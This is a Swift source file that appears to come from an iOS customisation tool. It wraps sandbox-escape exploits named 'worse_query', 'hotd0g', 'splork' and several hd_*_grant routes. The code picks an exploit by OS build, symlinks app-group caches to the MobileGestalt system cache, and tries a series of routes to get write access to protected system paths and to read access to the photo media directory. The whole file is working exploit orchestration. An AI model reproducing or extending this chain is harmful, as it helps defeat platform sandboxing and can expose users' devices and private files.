import Foundation
import Darwin
import Security

enum ExploitKind: String {
    case hotd0gWorse = "hotd0g + worse_query"
    case splork      = "splork (not linked)"
    case unknown     = "unknown"
}

enum SandboxError: Error, LocalizedError {
    case splorkNotLinked
    case grantFailed(String)

    var errorDescription: String? {
        switch self {
        case .splorkNotLinked:    return "splork exploit not linked in this build"
        case .grantFailed(let p): return "cannot grant sandbox access for \(p)"
        }
    }
}

struct SandboxManager {
    /// Used only as a fallback if entitlement lookup fails.
    static let defaultAppGroup = "group.cc.forcequit.splork"

    private static var activeGroup: String?
    private static var mgGranted = false
    private static let mgLock = NSLock()

    private static let mgCachesDir =
        "/private/var/containers/Shared/SystemGroup/"
        + "systemgroup.com.apple.mobilegestaltcache/Library/Caches"
    private static let mgPlistPath = mgCachesDir + "/com.apple.MobileGestalt.plist"

    // MARK: - build / exploit

    static func currentBuild() -> String {
        var size = 0
        sysctlbyname("kern.osversion", nil, &size, nil, 0)
        guard size > 0 else { return "" }
        var buf = [CChar](repeating: 0, count: size)
        if sysctlbyname("kern.osversion", &buf, &size, nil, 0) == 0 {
            return String(cString: buf)
        }
        return ""
    }

    static func currentExploit() -> ExploitKind {
        let b = currentBuild()
        guard !b.isEmpty else { return .unknown }
        return b <= "24C5037i" ? .hotd0gWorse : .splork
    }

    // MARK: - App Group entitlement lookup

    /// Reads `com.apple.security.application-groups` from this process's own
    /// code signature. That is the ground truth — `containerURLForSecurity...`
    /// returns nil if the group string doesn't match what was signed.
    static func entitledAppGroups() -> [String] {
        var out: [String] = []
        guard let task = SecTaskCreateFromSelf(nil) else { return out }
        let key = "com.apple.security.application-groups" as CFString
        if let val = SecTaskCopyValueForEntitlement(task, key, nil) {
            if let arr = val as? [String] {
                out = arr
            } else if let arr = val as? NSArray {
                out = arr.compactMap { $0 as? String }
            }
        }
        return out
    }

    /// Every group from the entitlement that actually resolves to a container.
    static func resolvableAppGroups() -> [String] {
        let entitled = entitledAppGroups()
        var out: [String] = []
        for g in entitled {
            if FileManager.default.containerURL(
                forSecurityApplicationGroupIdentifier: g) != nil {
                out.append(g)
            }
        }
        return out
    }

    static func activeAppGroupIdentifier() -> String? {
        return activeGroup
    }

    // MARK: - group path helpers

    static func groupCachesDir(for group: String) -> String? {
        guard let root = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: group) else { return nil }
        return root.appendingPathComponent("Library/Caches").path
    }

    static func groupCachesPlistPath() -> String? {
        guard let g = activeGroup,
              let dir = groupCachesDir(for: g) else { return nil }
        return dir + "/com.apple.MobileGestalt.plist"
    }

    static func groupCachesDir() -> String? {
        guard let g = activeGroup else { return nil }
        return groupCachesDir(for: g)
    }

    private static func ensureGroupLibrary(group: String) {
        guard let root = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: group) else { return }
        let library = root.appendingPathComponent("Library").path
        try? FileManager.default.createDirectory(
            atPath: library, withIntermediateDirectories: true, attributes: nil)
    }

    /// worse_query's clean_symlink() removes the symlink on return, which
    /// orphans a path-scoped extension. Recreate it right after.
    private static func recreateSymlink(group: String) {
        guard let root = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: group) else { return }
        let library = root.appendingPathComponent("Library").path
        let caches = root.appendingPathComponent("Library/Caches").path
        let fm = FileManager.default
        try? fm.createDirectory(atPath: library, withIntermediateDirectories: true, attributes: nil)
        try? fm.removeItem(atPath: caches)
        try? fm.createSymbolicLink(atPath: caches, withDestinationPath: mgCachesDir)
    }

    // MARK: - writability probes

    private static func canWrite(dir: String) -> Bool {
        let probe = dir + "/.splork_probe_\(UUID().uuidString)"
        let ok = FileManager.default.createFile(atPath: probe, contents: Data())
        if ok { try? FileManager.default.removeItem(atPath: probe) }
        return ok
    }

    private static func canWriteViaSymlink() -> Bool {
        guard let dir = groupCachesDir() else { return false }
        return canWrite(dir: dir)
    }

    // MARK: - MobileGestalt grant

    static func grantMobileGestalt() -> Bool {
        guard currentExploit() != .splork else {
            print("[grant] MobileGestalt: splork not linked")
            return false
        }

        mgLock.lock()
        defer { mgLock.unlock() }

        if mgGranted { return true }

        let altFlags = ProcessInfo.processInfo.operatingSystemVersion.majorVersion >= 26

        let entitled = entitledAppGroups()
        let resolvable = resolvableAppGroups()
        print("[grant] entitled app groups: \(entitled)")
        print("[grant] resolvable app groups: \(resolvable)")

        var candidates = resolvable
        if candidates.isEmpty {
            print("[grant] no resolvable App Group entitlement — worse_query cannot run")
            print("[grant] re-sign with Splork.entitlements.template and a profile that includes the App Group")
        } else {
            // Route 1: worse_query symlink per group.
            for g in candidates {
                activeGroup = g
                ensureGroupLibrary(group: g)
                let h = worse_query(mgCachesDir, g, altFlags, true)
                if h > 0 {
                    recreateSymlink(group: g)
                    let wDirect  = canWrite(dir: mgCachesDir)
                    let wSymlink = canWriteViaSymlink()
                    print("[grant] worse_query[\(g)] → handle \(h), writable direct=\(wDirect) symlink=\(wSymlink)")
                    if wDirect || wSymlink {
                        mgGranted = true
                        return true
                    }
                    print("[grant] worse_query[\(g)] gave handle but write refused — extension is read-only")
                } else {
                    print("[grant] worse_query[\(g)] returned \(h) (-1 group nil, -2 dlsym, -3 query, -4 symlink, -5 daemon reject, -6 no token)")
                }
            }
        }

        // Route 2: VoiceShortcuts bookmark (read-only).
        if let r = hd_grant(mgCachesDir), (r["ok"] as? Bool) == true {
            let wDirect  = canWrite(dir: mgCachesDir)
            let wSymlink = canWriteViaSymlink()
            print("[grant] hd_grant → writable direct=\(wDirect) symlink=\(wSymlink)")
            if wDirect || wSymlink { mgGranted = true; return true }
        } else {
            print("[grant] hd_grant failed")
        }

        // Route 3: fid
        if let r = hd_fid_grant(mgCachesDir), (r["ok"] as? Bool) == true {
            let w = canWrite(dir: mgCachesDir)
            print("[grant] hd_fid_grant → writable=\(w)")
            if w { mgGranted = true; return true }
        } else {
            print("[grant] hd_fid_grant failed")
        }

        // Route 4: read-only fallback
        if access(mgCachesDir, R_OK) == 0 || access(mgPlistPath, R_OK) == 0 {
            print("[grant] MobileGestalt readable only — no write route succeeded")
            mgGranted = true
            return true
        }

        print("[grant] MobileGestalt: all routes failed")
        return false
    }

    static func mobileGestaltWritable() -> Bool {
        return canWrite(dir: mgCachesDir) || canWriteViaSymlink()
    }

    // MARK: - generic grant

    private static func tryExact(_ path: String) -> Bool {
        if path.contains("systemgroup.com.apple.mobilegestaltcache") {
            return grantMobileGestalt()
        }

        let alt = ProcessInfo.processInfo.operatingSystemVersion.majorVersion >= 26
        let groups = resolvableAppGroups()
        for g in groups {
            if worse_query(path, g, alt, false) > 0 {
                print("[grant] \(path) → worse_query[\(g)] ok")
                return true
            }
        }

        if let r = hd_grant(path), (r["ok"] as? Bool) == true {
            print("[grant] \(path) → hd_grant bookmark ok")
            return true
        }
        if let r = hd_fid_grant(path), (r["ok"] as? Bool) == true {
            print("[grant] \(path) → hd_fid_grant ok")
            return true
        }
        if path.hasPrefix("/private/var/mobile/Media") {
            if let r = hd_photos_grant(path), (r["ok"] as? Bool) == true {
                print("[grant] \(path) → hd_photos_grant ok")
                return true
            }
        }
        return false
    }

    static func grant(_ path: String) throws {
        guard currentExploit() != .splork else { throw SandboxError.splorkNotLinked }
        if tryExact(path) { return }
        let parent = (path as NSString).deletingLastPathComponent
        if !parent.isEmpty && parent != path, tryExact(parent) { return }
        throw SandboxError.grantFailed(path)
    }

    static func grantDirectory(_ dir: String) throws {
        guard currentExploit() != .splork else { throw SandboxError.splorkNotLinked }
        if tryExact(dir) { return }
        throw SandboxError.grantFailed(dir)
    }
}